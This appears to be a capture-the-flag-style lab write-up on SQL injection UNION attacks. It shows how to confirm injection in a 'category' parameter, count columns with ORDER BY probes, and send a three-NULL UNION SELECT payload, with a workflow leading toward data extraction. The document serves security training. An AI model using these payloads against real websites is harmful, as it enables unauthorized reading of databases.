## Lab Objective

Determine the number of columns returned by the original SQL query by using a SQL injection UNION attack that returns an additional row containing NULL values.

---

# Vulnerability Type

**SQL Injection - UNION Attack**

The UNION operator allows an attacker to combine the result of the original SQL query with the result of another query.

To perform a successful UNION attack:

1. The injected query must return the same number of columns as the original query.
2. The data types of each column must be compatible.

---

# Testing Process

## 1. Identify Injection Point

Found the vulnerable endpoint:

```
GET /filter?category=Corporate+gifts
```

The parameter:

```
category
```

is vulnerable to SQL Injection.

---

# 2. Confirm SQL Injection

Added a single quote:

Payload:

```sql
Corporate gifts'
```

Response:

```
Internal Server Error
```

This indicates that the input is affecting the SQL query syntax.

---

# 3. Determine Number of Columns

To perform a UNION attack, first we need to know how many columns the original query returns.

Used:

```sql
ORDER BY
```

The database sorts results based on column numbers.

If the column number does not exist:

```
Database error
```

---

## Test 1

Payload:

```sql
Corporate gifts' ORDER BY 1--
```

Response:

```
200 OK
```

Meaning:

Column 1 exists.

---

## Test 2

Payload:

```sql
Corporate gifts' ORDER BY 4--
```

Response:

```
Internal Server Error
```

Meaning:

Column 4 does not exist.

---

# Result

The original query contains:

```
3 columns
```

Because:

```
ORDER BY 1 ✅

ORDER BY 2 ✅

ORDER BY 3 ✅

ORDER BY 4 ❌
```

---

# 4. Perform UNION Attack

After knowing the number of columns, send a UNION query with the same number of columns.

Payload:

```sql
' UNION SELECT NULL,NULL,NULL--
```

Explanation:

```
UNION SELECT

NULL

NULL

NULL
```

matches the original query:

```
3 columns
```

---

# Why Use NULL?

NULL is used because it is compatible with most SQL data types.

Example:

Original query:

```sql
SELECT name,description,price
FROM products
```

Injected query:

```sql
UNION SELECT NULL,NULL,NULL
```

Both return:

```
3 columns
```

---

# Final Payload

```sql
' UNION SELECT NULL,NULL,NULL--
```

---

# Lab Solution

The lab was solved after successfully determining that the query returns 3 columns and executing:

```sql
' UNION SELECT NULL,NULL,NULL--
```

---

# Methodology

SQL Injection UNION attack workflow:

```
Find Injection Point

↓

Confirm SQL Injection

↓

Determine Number of Columns

↓

Find Reflected Column

↓

Extract Data
```

---

# Key Takeaways

- UNION attacks require the same number of columns.
- ORDER BY is a quick way to identify column count.
- Increasing ORDER BY until an error reveals the maximum column number.
- NULL values are commonly used for UNION testing.
- Always comment out the remaining original SQL query.

---

# Burp Suite Workflow

Request:

```
GET /filter?category=Corporate+gifts
```

Testing in Repeater:

1. Add `'`
2. Test `ORDER BY`
3. Confirm column count
4. Send UNION payload

---

# Related Labs

Previous:

- SQL injection vulnerability in WHERE clause allowing retrieval of hidden data

Next:

- SQL injection UNION attack, finding a column containing text